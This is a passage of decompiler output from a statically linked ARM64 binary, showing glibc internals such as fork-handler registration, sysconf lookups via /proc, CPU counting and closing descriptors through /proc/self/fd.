    if (PTR_FUN_0051fb20 != (undefined *)0x0) {
      FUN_00482708(auStack_130);
    }
  }
  else {
    iVar6 = FUN_0047a780();
    if (iVar6 != 0) {
      lVar9 = tpidr_el0;
      uVar17 = *(undefined4 *)(lVar9 + 0x50);
LAB_00441794:
      FUN_00441ea0(2,bVar4,uVar7);
      if (iVar6 < 0) {
        *(undefined4 *)(lVar9 + 0x50) = uVar17;
      }
      goto LAB_004417ac;
    }
    DAT_00533a40 = DAT_00533a40 + 4;
  }
  puVar1 = PTR_DAT_0051fec8;
  *(undefined8 *)(PTR_DAT_0051fec8 + 0x10) = 0;
  *(undefined8 *)(puVar1 + 0x18) = 0;
  *(undefined8 *)puVar1 = 0;
  *(undefined8 *)(puVar1 + 8) = 0;
  *(undefined4 *)(puVar1 + 0x10) = 1;
  *(undefined8 *)(puVar1 + 0x20) = 0;
  *(undefined8 *)(puVar1 + 0x28) = 0;
  puVar1 = PTR_DAT_0051fb90;
  *(undefined8 *)(PTR_DAT_0051fb90 + 0x10) = 0;
  *(undefined8 *)(puVar1 + 0x18) = 0;
  *(undefined4 *)(puVar1 + 0x10) = 1;
  puVar2 = PTR_DAT_0051fe10;
  *(undefined8 *)puVar1 = 0;
  *(undefined8 *)(puVar1 + 8) = 0;
  *(undefined8 *)(puVar1 + 0x20) = 0;
  *(undefined8 *)(puVar1 + 0x28) = 0;
  plVar16 = (long *)PTR_DAT_0051fed0;
  uVar8 = *(ulong *)puVar2;
  if (uVar8 == 0) {
    plVar18 = *(long **)PTR_DAT_0051fed0;
  }
  else {
    plVar12 = (long *)(uVar8 & 0xfffffffffffffffe);
    if ((uVar8 & 1) == 0) {
      lVar9 = *plVar12;
      plVar12 = (long *)plVar12[1];
      *(long **)(lVar9 + 8) = plVar12;
      plVar16 = (long *)PTR_DAT_0051fed0;
      *plVar12 = lVar9;
      *(undefined8 *)puVar2 = 0;
      plVar18 = (long *)*plVar16;
    }
    else {
      plVar18 = *(long **)PTR_DAT_0051fed0;
      plVar13 = (long *)plVar18[1];
      puVar15 = (undefined8 *)PTR_DAT_0051fed0;
      plVar14 = plVar18;
      if (plVar13 == (long *)PTR_DAT_0051fed0) {
        plVar14 = *(long **)PTR_DAT_0051fbe8;
        plVar13 = (long *)plVar14[1];
        puVar15 = (undefined8 *)PTR_DAT_0051fbe8;
        if (plVar13 != (long *)PTR_DAT_0051fbe8) goto LAB_0044188c;
      }
      else {
LAB_0044188c:
        if (plVar12 != plVar13) {
          FUN_00460a80("l->next->prev == elem","../sysdeps/nptl/fork.h",0x55,"reclaim_stacks");
        }
        *plVar12 = (long)plVar14;
        plVar12[1] = (long)puVar15;
        *puVar15 = plVar12;
        plVar18 = (long *)*plVar16;
      }
      *(undefined8 *)puVar2 = 0;
    }
  }
  puVar2 = PTR_DAT_0051fdc0;
  puVar1 = PTR_FUN_0051fc50;
  lVar9 = tpidr_el0;
  if (plVar18 == plVar16) {
    puVar15 = *(undefined8 **)PTR_DAT_0051fb50;
    plVar12 = (long *)PTR_DAT_0051fb50;
    if (puVar15 != (undefined8 *)PTR_DAT_0051fb50) goto LAB_004415bc;
  }
  else {
    do {
      if ((long *)(lVar9 + -0x720) != plVar18 + -0x18) {
        lVar11 = *(long *)puVar2;
        *(undefined4 *)(plVar18 + 2) = 0;
        *(long *)puVar2 = plVar18[0x7b] + lVar11;
        if ((*(byte *)(plVar18 + 0x6a) & 1) != 0) {
          plVar12 = plVar18 + 0x4b;
          thunk_FUN_00400290(plVar18 + 10,0,0x200);
          *(undefined1 *)(plVar18 + 0x6a) = 0;
          do {
            if (*plVar12 != 0) {
              thunk_FUN_00400290(*plVar12,0,0x200);
              *(undefined1 *)(plVar18 + 0x6a) = 1;
            }
            plVar12 = plVar12 + 1;
          } while (plVar18 + 0x6a != plVar12);
        }
        if (puVar1 != (undefined *)0x0) {
          FUN_004647a4(plVar18 + -0x18);
        }
      }
      plVar18 = (long *)*plVar18;
    } while (plVar18 != plVar16);
    puVar15 = *(undefined8 **)PTR_DAT_0051fb50;
    plVar12 = (long *)PTR_DAT_0051fb50;
    if (puVar15 != (undefined8 *)PTR_DAT_0051fb50) {
LAB_004415bc:
      plVar12 = (long *)PTR_DAT_0051fb50;
      bVar5 = PTR_FUN_0051fc50 != (undefined *)0x0;
      do {
        if (bVar5 && (long *)(lVar9 + -0x720) != puVar15 + -0x18) {
          FUN_004647a4();
        }
        puVar15 = (undefined8 *)*puVar15;
      } while (puVar15 != plVar12);
    }
    puVar1 = PTR_DAT_0051fbe8;
    if ((long *)*plVar16 != plVar16) {
      ((long *)*plVar16)[1] = (long)PTR_DAT_0051fbe8;
      plVar18 = (long *)plVar16[1];
      lVar11 = *(long *)puVar1;
      *plVar18 = lVar11;
      *(long **)(lVar11 + 8) = plVar18;
      *(long *)puVar1 = *plVar16;
    }
  }
  lVar11 = *(long *)(lVar9 + -0x660);
  plVar18 = *(long **)(lVar9 + -0x658);
  *(long **)(lVar11 + 8) = plVar18;
  *plVar18 = lVar11;
  *plVar16 = (long)plVar16;
  plVar16[1] = (long)plVar16;
  *plVar12 = (long)plVar12;
  plVar12[1] = (long)plVar12;
  lVar11 = lVar9 + -0x660;
  if (*(int *)(lVar9 + -0x30c) == 2) {
    *(long **)(lVar9 + -0x660) = plVar12;
    *(long **)(lVar9 + -0x658) = plVar12;
    plVar12[1] = lVar11;
    DataMemoryBarrier(2,3);
    *plVar12 = lVar11;
  }
  else {
    *(long **)(lVar9 + -0x660) = plVar16;
    *(long **)(lVar9 + -0x658) = plVar16;
    plVar16[1] = lVar11;
    DataMemoryBarrier(2,3);
    *plVar16 = lVar11;
  }
  iVar6 = 0;
  FUN_00441ea0(1,bVar4,uVar7);
LAB_004417ac:
  if (local_68 - *(long *)PTR_DAT_0051fb38 == 0) {
    return iVar6;
  }
  FUN_00446880(PTR_DAT_0051fb38,0,local_68 - *(long *)PTR_DAT_0051fb38);
}

// ---- FUN_00441a20 @ 00441a20 ----
undefined8 FUN_00441a20(undefined8 param_1,undefined8 param_2,undefined8 param_3,undefined8 param_4)

{
  long lVar1;
  int iVar2;
  ulong uVar3;
  undefined8 *puVar4;
  
  iVar2 = FUN_004b0730(0,1,&DAT_00533b00);
  if (iVar2 != 0) {
    FUN_00431100(&DAT_00533b00);
  }
  if (DAT_00533b08 == 0) {
    DAT_00533b20 = &DAT_00533b28;
    DAT_00533b18 = _UNK_004e1518;
    DAT_00533b10 = 0;
LAB_00441a80:
    puVar4 = (undefined8 *)(DAT_00533b20 + DAT_00533b10 * 0x28);
LAB_00441a94:
    DAT_00533b10 = DAT_00533b10 + 1;
    if (puVar4 != (undefined8 *)0x0) {
      *puVar4 = param_1;
      puVar4[1] = param_2;
      puVar4[2] = param_3;
      puVar4[3] = param_4;
      lVar1 = DAT_00533b08 + 1;
      if (DAT_00533b08 != -1) {
        DAT_00533b08 = lVar1;
        puVar4[4] = lVar1;
        iVar2 = FUN_004b09a0(0,&DAT_00533b00);
        if (1 < iVar2) {
          FUN_00431204(&DAT_00533b00);
        }
        return 0;
      }
      FUN_0042b340("fork handler counter overflow");
    }
  }
  else {
    if (DAT_00533b18 == -1) {
      iVar2 = FUN_004b09a0(0,&DAT_00533b00);
      goto joined_r0x00441b4c;
    }
    if (DAT_00533b10 != DAT_00533b18) goto LAB_00441a80;
    uVar3 = FUN_00479ca0(&DAT_00533b10,&DAT_00533b28,0x28);
    if ((uVar3 & 1) != 0) {
      puVar4 = (undefined8 *)(DAT_00533b20 + DAT_00533b10 * 0x28);
      goto LAB_00441a94;
    }
    if (DAT_00533b20 != &DAT_00533b28) {
      FUN_0043a32c(DAT_00533b20);
    }
    DAT_00533b20 = &DAT_00533b28;
    DAT_00533b10 = _DAT_004e1520;
    DAT_00533b18 = _UNK_004e1528;
  }
  iVar2 = FUN_004b09a0(0,&DAT_00533b00);
joined_r0x00441b4c:
  if (1 < iVar2) {
    FUN_00431204(&DAT_00533b00);
  }
  return 0xc;
}

// ---- FUN_00442d80 @ 00442d80 ----
void FUN_00442d80(uint param_1)

{
  byte bVar1;
  undefined8 uVar2;
  int iVar3;
  byte *pbVar4;
  byte *pbVar5;
  byte *extraout_x1;
  undefined *puVar6;
  long lVar7;
  ulong uVar8;
  byte *local_58 [2];
  byte abStack_48 [32];
  long local_28;
  
  uVar8 = (ulong)param_1;
  local_28 = *(long *)PTR_DAT_0051fb38;
  pbVar5 = (byte *)0x0;
  if (param_1 == 0xbb) {
    uVar2 = ctr_el0;
    pbVar4 = (byte *)(long)(4 << (ulong)((uint)uVar2 & 0xf));
    goto switchD_004430c8_default;
  }
  if (param_1 == 0xbe) {
    uVar2 = ctr_el0;
    pbVar4 = (byte *)(long)(4 << (ulong)((uint)uVar2 >> 0x10 & 0xf));
    goto switchD_004430c8_default;
  }
  pbVar4 = PTR_DAT_0051fb38;
  if (0x8b < (int)param_1) {
    if (param_1 == 0xf9) {
      pbVar4 = *(byte **)PTR_DAT_0051fe88;
      if (*(byte **)PTR_DAT_0051fe88 == (byte *)0x0) {
        lVar7 = local_28 - *(long *)PTR_DAT_0051fb38;
        pbVar4 = PTR_DAT_0051fb38;
        puVar6 = (undefined *)0x0;
        if (lVar7 == 0) {
          FUN_00460a80("GLRO(dl_minsigstacksize) != 0","../sysdeps/unix/sysv/linux/sysconf.c",0x57,
                       "linux_sysconf");
        }
        goto LAB_00443440;
      }
    }
    else if (param_1 == 0xfa) {
      lVar7 = *(long *)PTR_DAT_0051fe88;
      if (lVar7 == 0) {
        lVar7 = local_28 - *(long *)PTR_DAT_0051fb38;
        puVar6 = (undefined *)0x0;
        if (lVar7 == 0) {
          FUN_00460a80("minsigstacksize != 0","../sysdeps/unix/sysv/linux/sysconf-sigstksz.h",0x19,
                       "sysconf_sigstksz");
        }
        goto LAB_00443440;
      }
      pbVar4 = (byte *)(lVar7 << 2);
      if (lVar7 < 0x1400) {
        pbVar4 = (byte *)0x5000;
      }
    }
    else {
      if (param_1 != 0x95) {
        if (0xb2 < (int)param_1) {
          switch(param_1) {
          case 0xb3:
          case 0xb5:
          case 0xb6:
          case 0xb7:
          case 0xb8:
          case 0xed:
          case 0xee:
          case 0xf0:
          case 0xf2:
          case 0xf3:
          case 0xf4:
          case 0xf5:
          case 0xf6:
            goto code_r0x00442fec;
          case 0xb4:
code_r0x00443178:
            pbVar4 = (byte *)0x40;
            break;
          case 0xb9:
          case 0xba:
          case 0xbb:
          case 0xbc:
          case 0xbd:
          case 0xbe:
          case 0xbf:
          case 0xc0:
          case 0xc1:
          case 0xc2:
          case 0xc3:
          case 0xc4:
          case 0xc5:
          case 0xc6:
          case 199:
code_r0x0044316c:
            pbVar4 = (byte *)0x0;
            break;
          default:
            goto code_r0x00442fd4;
          case 0xeb:
          case 0xec:
            goto code_r0x00442e8c;
          case 0xef:
code_r0x00443200:
            pbVar4 = (byte *)0x1;
          }
          goto switchD_004430c8_default;
        }
LAB_004431ac:
        uVar8 = 1L << ((ulong)(param_1 - 0x7d) & 0x3f);
        if ((uVar8 & 0x1fff7a8fffee0b) != 0) goto code_r0x00442fec;
        if ((uVar8 & 0x8430001180) == 0) {
          if ((uVar8 & 0x20000140000074) == 0) goto code_r0x00442fd4;
          goto code_r0x00443200;
        }
      }
code_r0x00442e8c:
      pbVar4 = (byte *)0x31069;
    }
    goto switchD_004430c8_default;
  }
  if (0x89 < (int)param_1) goto code_r0x00442e8c;
  if (param_1 == 3) {
    iVar3 = FUN_004440e0("/proc/sys/kernel/ngroups_max",0x80000);
    if (iVar3 == -1) {
code_r0x00443074:
      pbVar4 = (byte *)0x10000;
      goto switchD_004430c8_default;
    }
LAB_00442f1c:
    lVar7 = tpidr_el0;
    do {
      pbVar5 = (byte *)FUN_004442c0(iVar3,abStack_48,0x1f);
      if (pbVar5 != (byte *)0xffffffffffffffff) {
        FUN_00443e60(iVar3);
        if ((long)pbVar5 < 1) goto LAB_00442fc8;
        abStack_48[(long)pbVar5] = 0;
        pbVar4 = (byte *)FUN_0041efa0(abStack_48,local_58,10);
        pbVar5 = local_58[0];
        if (local_58[0] == abStack_48) goto LAB_00442fc8;
        bVar1 = *local_58[0];
        pbVar5 = (byte *)(ulong)bVar1;
        if (bVar1 != 0 && bVar1 != 10) goto LAB_00442fc8;
        goto switchD_004430c8_default;
      }
    } while (*(int *)(lVar7 + 0x50) == 4);
    FUN_00443e60(iVar3);
    pbVar5 = extraout_x1;
LAB_00442fc8:
    if (param_1 < 0x2e) {
      uVar8 = 0x4431ac;
      switch(param_1) {
      case 0:
      case 6:
      case 0x17:
      case 0x18:
      case 0x1b:
      case 0x20:
      case 0x22:
      case 0x23:
        goto code_r0x00442fec;
      case 1:
        lVar7 = local_28 - *(long *)PTR_DAT_0051fb38;
        puVar6 = (undefined *)0x0;
        pbVar4 = PTR_DAT_0051fb38;
        if (lVar7 == 0) {
          FUN_0047a880(PTR_DAT_0051fb38,0,0);
          return;
        }
        goto LAB_00443440;
      case 2:
        iVar3 = FUN_00444500();
        pbVar4 = (byte *)(long)iVar3;
        break;
      case 3:
        goto code_r0x00443074;
      case 4:
        iVar3 = FUN_00444540();
        pbVar4 = (byte *)(long)iVar3;
        break;
      case 5:
code_r0x00443184:
        pbVar4 = (byte *)0x10;
        break;
      case 7:
      case 8:
        goto code_r0x00443200;
      default:
        goto code_r0x00442e8c;
      case 0x19:
code_r0x00443130:
        pbVar4 = (byte *)0x14;
        break;
      case 0x1a:
      case 0x21:
code_r0x004430d0:
        pbVar4 = (byte *)0x7fffffff;
        break;
      case 0x1c:
        pbVar4 = (byte *)0x8000;
        break;
      case 0x1e:
        iVar3 = FUN_004445c0((long)(short)(&switchD_004431a8::switchdataD_004e1998)[param_1] * 4 +
                             0x4431ac,pbVar5);
        pbVar4 = (byte *)(long)iVar3;
        break;
      case 0x1f:
      case 0x2a:
code_r0x00443154:
        pbVar4 = (byte *)0x20;
        break;
      case 0x24:
      case 0x26:
        pbVar4 = (byte *)0x63;
        break;
      case 0x25:
      case 0x2b:
      case 0x2d:
code_r0x00443100:
        pbVar4 = (byte *)0x800;
        break;
      case 0x27:
        pbVar4 = (byte *)0x3e8;
        break;
      case 0x28:
code_r0x004430dc:
        pbVar4 = (byte *)0xff;
        break;
      case 0x29:
        goto code_r0x00442fd4;
      case 0x2c:
code_r0x004430e8:
        pbVar4 = (byte *)0x7fff;
      }
    }
    else {
code_r0x00442fd4:
      lVar7 = tpidr_el0;
      *(undefined4 *)(lVar7 + 0x50) = 0x16;
code_r0x00442fec:
      pbVar4 = (byte *)0xffffffffffffffff;
    }
    goto switchD_004430c8_default;
  }
  if (param_1 == 0x22) {
    iVar3 = FUN_004443c0(0xb,local_58);
    pbVar4 = local_58[0];
    if (iVar3 != 0) {
      iVar3 = FUN_004440e0("/proc/sys/kernel/rtsig-max",0x80000);
      if (iVar3 != -1) goto LAB_00442f1c;
      pbVar4 = (byte *)0xffffffffffffffff;
    }
    goto switchD_004430c8_default;
  }
  if (param_1 == 0) {
    iVar3 = FUN_004443c0(3,local_58);
    pbVar4 = (byte *)0x20000;
    if (((iVar3 == 0) && ((byte *)0x7ffff < local_58[0])) &&
       (pbVar4 = (byte *)((ulong)local_58[0] >> 2), (byte *)0x600000 < pbVar4)) {
      pbVar4 = (byte *)0x600000;
    }
    goto switchD_004430c8_default;
  }
  if (0x5a < (int)param_1) {
    if (0x7c < (int)param_1) goto LAB_004431ac;
    if ((int)param_1 < 0x65) {
      uVar8 = 1L << ((ulong)(param_1 - 0x5b) & 0x3f);
      if ((uVar8 & 0x38d) != 0) goto code_r0x00443200;
      if ((uVar8 & 0x30) != 0) goto code_r0x00442e8c;
      if ((uVar8 & 0x42) == 0) goto code_r0x00442fd4;
      pbVar4 = (byte *)0xffffffffffffffff;
    }
    else {
      pbVar4 = (byte *)0x8;
      switch(param_1) {
      case 0x66:
      case 0x73:
        goto code_r0x004430dc;
      case 0x67:
        goto code_r0x0044316c;
      case 0x68:
      case 0x79:
      case 0x7a:
      case 0x7b:
      case 0x7c:
        goto code_r0x004430d0;
      case 0x69:
        pbVar4 = (byte *)0xffffffff80000000;
        break;
      case 0x6a:
        goto code_r0x00443178;
      case 0x6b:
        goto code_r0x00443154;
      case 0x6c:
        goto code_r0x00443184;
      case 0x6d:
        goto code_r0x00443130;
      case 0x6e:
      case 0x71:
        goto code_r0x004430e8;
      case 0x6f:
        pbVar4 = (byte *)0x7f;
        break;
      case 0x70:
        pbVar4 = (byte *)0xffffffffffffff80;
        break;
      case 0x72:
        pbVar4 = (byte *)0xffffffffffff8000;
        break;
      case 0x74:
        pbVar4 = (byte *)0xffffffff;
        break;
      case 0x75:
        goto code_r0x00442fec;
      case 0x76:
        pbVar4 = (byte *)0xffff;
        break;
      case 0x77:
        pbVar4 = (byte *)0x1000;
        break;
      case 0x78:
        goto code_r0x00443100;
      }
    }
    goto switchD_004430c8_default;
  }
  if ((int)param_1 < 0x47) {
    if ((int)param_1 < 0x2e) {
      if (-1 < (int)param_1) goto LAB_00442fc8;
    }
    else {
      uVar8 = 1L << ((ulong)(param_1 - 0x2e) & 0x3f);
      if ((uVar8 & 0x1fbf98) != 0) goto code_r0x00442fec;
      if ((uVar8 & 0x600067) != 0) goto code_r0x00442e8c;
      pbVar4 = (byte *)0x400;
      if ((uVar8 & 0x1804000) != 0) goto switchD_004430c8_default;
    }
    goto code_r0x00442fd4;
  }
  uVar8 = 0x4432a4;
  switch(param_1) {
  case 0x48:
    goto code_r0x00443154;
  case 0x49:
  case 0x5a:
    pbVar4 = (byte *)0x4;
    break;
  case 0x4a:
    pbVar4 = (byte *)0x400;
    break;
  case 0x4b:
    pbVar4 = *(byte **)PTR_DAT_0051fe88;
    if (pbVar4 == (byte *)0x0) {
      lVar7 = local_28 - *(long *)PTR_DAT_0051fb38;
      pbVar4 = PTR_DAT_0051fb38;
      puVar6 = (undefined *)0x0;
      if (lVar7 == 0) {
        FUN_00460a80("pthread_stack_min != 0",
                     "../sysdeps/unix/sysv/linux/sysconf-pthread_stack_min.h",0x1a,
                     "__get_pthread_stack_min");
      }
      goto LAB_00443440;
    }
    if ((long)pbVar4 < 0x20000) {
      pbVar4 = (byte *)0x20000;
    }
    break;
  case 0x4c:
    goto code_r0x00442fec;
  case 0x4d:
  case 0x4e:
  case 0x4f:
  case 0x50:
  case 0x51:
  case 0x52:
    goto code_r0x00442e8c;
  case 0x53:
    iVar3 = FUN_00444b50();
    pbVar4 = (byte *)(long)iVar3;
    break;
  case 0x54:
    iVar3 = FUN_00444b04();
    pbVar4 = (byte *)(long)iVar3;
    break;
  case 0x55:
    lVar7 = local_28 - *(long *)PTR_DAT_0051fb38;
    puVar6 = (undefined *)0x0;
    if (lVar7 == 0) {
      FUN_00444ba0(PTR_DAT_0051fb38,0,0);
      return;
    }
    goto LAB_00443440;
  case 0x56:
    lVar7 = local_28 - *(long *)PTR_DAT_0051fb38;
    puVar6 = (undefined *)0x0;
    if (lVar7 == 0) {
      FUN_00444c60(PTR_DAT_0051fb38,0,0);
      return;
    }
    goto LAB_00443440;
  case 0x57:
    goto code_r0x004430d0;
  case 0x58:
    pbVar4 = (byte *)0x2000;
    break;
  case 0x59:
    pbVar4 = (byte *)0x2bc;
    break;
  default:
    pbVar4 = (byte *)0x100;
  }
switchD_004430c8_default:
  uVar8 = local_28 - *(long *)PTR_DAT_0051fb38;
  lVar7 = 0;
  puVar6 = PTR_DAT_0051fb38;
  if (uVar8 == 0) {
    return;
  }
LAB_00443440:
  FUN_00446880(pbVar4,puVar6,lVar7,uVar8);
}

// ---- FUN_00443c20 @ 00443c20 ----

undefined1  [16] FUN_00443c20(ulong param_1)

{
  long lVar1;
  undefined1 auVar2 [16];
  undefined1 auVar3 [16];
  
  CallSupervisor(0);
  if (param_1 < 0xfffffffffffff001) {
    auVar2._8_8_ = 0xffffffffffffff9c;
    auVar2._0_8_ = param_1;
    return auVar2;
  }
  lVar1 = tpidr_el0;
  *(int *)(lVar1 + 0x50) = -(int)param_1;
  auVar3._8_8_ = 0x50;
  auVar3._0_8_ = 0xffffffff;
  return auVar3;
}

// ---- FUN_00444960 @ 00444960 ----

int FUN_00444960(void)

{
  int iVar1;
  char *pcVar2;
  int iVar3;
  long *local_458;
  long *plStack_450;
  undefined1 auStack_448 [1000];
  undefined8 local_60;
  long local_48;
  
  local_60 = 0;
  iVar3 = 0;
  local_48 = *(long *)PTR_DAT_0051fb38;
  local_458 = &local_48;
  plStack_450 = &local_48;
  iVar1 = FUN_004440e0("/proc/stat",0x80000);
  if (iVar1 != -1) {
    iVar3 = 0;
    while ((((pcVar2 = (char *)FUN_00444620(iVar1,auStack_448,&local_458,&plStack_450,&local_48),
             pcVar2 != (char *)0x0 && (*pcVar2 == 'c')) && (pcVar2[1] == 'p')) && (pcVar2[2] == 'u')
           )) {
      if ((byte)pcVar2[3] - 0x30 < 10) {
        iVar3 = iVar3 + 1;
      }
    }
    FUN_00443e60(iVar1);
  }
  if (local_48 - *(long *)PTR_DAT_0051fb38 != 0) {
    FUN_00446880(PTR_DAT_0051fb38,0,local_48 - *(long *)PTR_DAT_0051fb38);
  }
  return iVar3;
}

// ---- FUN_00445400 @ 00445400 ----

long FUN_00445400(long param_1,undefined8 param_2,long param_3)

{
  undefined1 *puVar1;
  int iVar2;
  int iVar3;
  long lVar4;
  uint uVar5;
  undefined1 *puVar6;
  byte *pbVar7;
  bool bVar8;
  long extraout_x10;
  code *extraout_x11;
  undefined8 extraout_x12;
  undefined1 *puVar9;
  ulong uVar10;
  undefined1 auVar11 [12];
  undefined1 auStack_448 [16];
  ushort uStack_438;
  byte bStack_435;
  undefined8 uStack_50;
  long lStack_48;
  undefined8 uStack_40;
  undefined8 uStack_38;
  
  if ((param_1 == 0) || (param_3 == 0)) {
LAB_00445444:
    lVar4 = FUN_00456820();
    return lVar4;
  }
  FUN_00445c00(0xffffffffffffffea);
  CallSupervisor(0);
  if (extraout_x10 != 0) {
    if (-1 < extraout_x10) {
      return extraout_x10;
    }
    goto LAB_00445444;
  }
  auVar11 = (*extraout_x11)(0x1b3,extraout_x12);
  CallSupervisor(0);
  uStack_40 = 0;
  uStack_38 = 0x44545c;
  uStack_50 = 0;
  uVar10 = auVar11._0_8_ & 0xffffffff;
  lStack_48 = *(long *)PTR_DAT_0051fb38;
  iVar2 = FUN_004440e0(0x5d,"/proc/self/fd/",0x4000,0);
  if (iVar2 == -1) {
    lVar4 = tpidr_el0;
    if ((auVar11._8_4_ & (uint)(*(int *)(lVar4 + 0x50) - 0x17U < 2 || *(int *)(lVar4 + 0x50) == 0xc)
        ) != 0) {
      if (auVar11._0_4_ != 0x7fffffff) {
        while( true ) {
          iVar2 = FUN_00443e00(uVar10);
          if (iVar2 == 0) break;
          if (((iVar2 == -1) && (*(int *)(lVar4 + 0x50) != 9)) ||
             (uVar5 = (int)uVar10 + 1, uVar10 = (ulong)uVar5, uVar5 == 0x7fffffff)) break;
        }
      }
      iVar2 = FUN_004440e0("/proc/self/fd/",0x4000,0);
      if (iVar2 != -1) goto LAB_004454dc;
    }
    lVar4 = 0;
  }
  else {
LAB_004454dc:
LAB_004454e0:
    do {
      lVar4 = FUN_0047a720(iVar2,auStack_448,0x400);
      if (lVar4 == -1) break;
      if (lVar4 == 0) {
        lVar4 = 1;
        goto LAB_00445628;
      }
      puVar1 = auStack_448 + lVar4;
      bVar8 = false;
      uVar5 = (uint)bStack_435;
      puVar9 = auStack_448 + uStack_438;
      puVar6 = auStack_448;
      if (bStack_435 == 0x2e) goto LAB_0044558c;
      while( true ) {
        uVar5 = uVar5 - 0x30;
        if (uVar5 < 10) {
          pbVar7 = puVar6 + 0x13;
          iVar3 = 0;
          do {
            iVar3 = uVar5 + iVar3 * 10;
            pbVar7 = pbVar7 + 1;
            uVar5 = *pbVar7 - 0x30;
          } while (uVar5 < 10);
        }
        else {
          iVar3 = 0;
        }
        if (iVar2 == iVar3 || iVar3 < auVar11._0_4_) goto LAB_0044558c;
        FUN_00443e00();
        if (puVar1 == puVar9) break;
        bVar8 = true;
        puVar6 = puVar9;
        while( true ) {
          uVar5 = (uint)(byte)puVar6[0x13];
          puVar9 = puVar6 + *(ushort *)(puVar6 + 0x10);
          if (uVar5 != 0x2e) break;
LAB_0044558c:
          puVar6 = puVar9;
          if (puVar1 == puVar9) {
            if (bVar8) goto LAB_00445598;
            goto LAB_004454e0;
          }
        }
      }
LAB_00445598:
      lVar4 = FUN_00443860(iVar2,0,0);
    } while (-1 < lVar4);
    lVar4 = 0;
LAB_00445628:
    FUN_00443e00(iVar2);
  }
  if (lStack_48 - *(long *)PTR_DAT_0051fb38 == 0) {
    return lVar4;
  }
  FUN_00446880(PTR_DAT_0051fb38,0,lStack_48 - *(long *)PTR_DAT_0051fb38);
}

// ---- FUN_00445450 @ 00445450 ----

undefined8 FUN_00445450(void)

{
  undefined1 *puVar1;
  int iVar2;
  int iVar3;
  long lVar4;
  uint uVar5;
  undefined1 *puVar6;
  byte *pbVar7;
  bool bVar8;
  code *in_x11;
  undefined1 *puVar9;
  undefined8 uVar10;
  ulong uVar11;
  undefined1 auVar12 [12];
  undefined1 auStack_448 [16];
  ushort uStack_438;
  byte bStack_435;
  undefined8 uStack_50;
  long lStack_48;
  undefined8 uStack_40;
  undefined8 uStack_38;
  
  auVar12 = (*in_x11)();
  CallSupervisor(0);
  uStack_40 = 0;
  uStack_38 = 0x44545c;
  uStack_50 = 0;
  uVar11 = auVar12._0_8_ & 0xffffffff;
  lStack_48 = *(long *)PTR_DAT_0051fb38;
  iVar2 = FUN_004440e0(0x5d,"/proc/self/fd/",0x4000,0);
  if (iVar2 == -1) {
    lVar4 = tpidr_el0;
    if ((auVar12._8_4_ & (uint)(*(int *)(lVar4 + 0x50) - 0x17U < 2 || *(int *)(lVar4 + 0x50) == 0xc)
        ) != 0) {
      if (auVar12._0_4_ != 0x7fffffff) {
        while( true ) {
          iVar2 = FUN_00443e00(uVar11);
          if (iVar2 == 0) break;
          if (((iVar2 == -1) && (*(int *)(lVar4 + 0x50) != 9)) ||
             (uVar5 = (int)uVar11 + 1, uVar11 = (ulong)uVar5, uVar5 == 0x7fffffff)) break;
        }
      }
      iVar2 = FUN_004440e0("/proc/self/fd/",0x4000,0);
      if (iVar2 != -1) goto LAB_004454dc;
    }
    uVar10 = 0;
  }
  else {
LAB_004454dc:
LAB_004454e0:
    do {
      lVar4 = FUN_0047a720(iVar2,auStack_448,0x400);
      if (lVar4 == -1) break;
      if (lVar4 == 0) {
        uVar10 = 1;
        goto LAB_00445628;
      }
      puVar1 = auStack_448 + lVar4;
      bVar8 = false;
      uVar5 = (uint)bStack_435;
      puVar9 = auStack_448 + uStack_438;
      puVar6 = auStack_448;
      if (bStack_435 == 0x2e) goto LAB_0044558c;
      while( true ) {
        uVar5 = uVar5 - 0x30;
        if (uVar5 < 10) {
          pbVar7 = puVar6 + 0x13;
          iVar3 = 0;
          do {
            iVar3 = uVar5 + iVar3 * 10;
            pbVar7 = pbVar7 + 1;
            uVar5 = *pbVar7 - 0x30;
          } while (uVar5 < 10);
        }
        else {
          iVar3 = 0;
        }
        if (iVar2 == iVar3 || iVar3 < auVar12._0_4_) goto LAB_0044558c;
        FUN_00443e00();
        if (puVar1 == puVar9) break;
        bVar8 = true;
        puVar6 = puVar9;
        while( true ) {
          uVar5 = (uint)(byte)puVar6[0x13];
          puVar9 = puVar6 + *(ushort *)(puVar6 + 0x10);
          if (uVar5 != 0x2e) break;
LAB_0044558c:
          puVar6 = puVar9;
          if (puVar1 == puVar9) {
            if (bVar8) goto LAB_00445598;
            goto LAB_004454e0;
          }
        }
      }
LAB_00445598:
      lVar4 = FUN_00443860(iVar2,0,0);
    } while (-1 < lVar4);
    uVar10 = 0;
LAB_00445628:
    FUN_00443e00(iVar2);
  }
  if (lStack_48 - *(long *)PTR_DAT_0051fb38 == 0) {
    return uVar10;
  }
  FUN_00446880(PTR_DAT_0051fb38,0,lStack_48 - *(long *)PTR_DAT_0051fb38);
}

// ---- FUN_00445480 @ 00445480 ----

undefined8 FUN_00445480(int param_1,byte param_2)

{
  undefined1 *puVar1;
  int iVar2;
  int iVar3;
  long lVar4;
  uint uVar5;
  undefined1 *puVar6;
  byte *pbVar7;
  bool bVar8;
  undefined1 *puVar9;
  undefined8 uVar10;
  undefined1 auStack_448 [16];
  ushort local_438;
  byte local_435;
  undefined8 local_50;
  long local_48;
  
  local_50 = 0;
  local_48 = *(long *)PTR_DAT_0051fb38;
  iVar2 = FUN_004440e0("/proc/self/fd/",0x4000,0);
  if (iVar2 == -1) {
    lVar4 = tpidr_el0;
    if ((param_2 & (*(int *)(lVar4 + 0x50) - 0x17U < 2 || *(int *)(lVar4 + 0x50) == 0xc)) != 0) {
      iVar2 = param_1;
      if (param_1 != 0x7fffffff) {
        while (iVar3 = FUN_00443e00(iVar2), iVar3 != 0) {
          if (((iVar3 == -1) && (*(int *)(lVar4 + 0x50) != 9)) ||
             (iVar2 = iVar2 + 1, iVar2 == 0x7fffffff)) break;
        }
      }
      iVar2 = FUN_004440e0("/proc/self/fd/",0x4000,0);
      if (iVar2 != -1) goto LAB_004454dc;
    }
    uVar10 = 0;
  }
  else {
LAB_004454dc:
LAB_004454e0:
    do {
      lVar4 = FUN_0047a720(iVar2,auStack_448,0x400);
      if (lVar4 == -1) break;
      if (lVar4 == 0) {
        uVar10 = 1;
        goto LAB_00445628;
      }
      puVar1 = auStack_448 + lVar4;
      bVar8 = false;
      uVar5 = (uint)local_435;
      puVar9 = auStack_448 + local_438;
      puVar6 = auStack_448;
      if (local_435 == 0x2e) goto LAB_0044558c;
      while( true ) {
        uVar5 = uVar5 - 0x30;
        if (uVar5 < 10) {
          pbVar7 = puVar6 + 0x13;
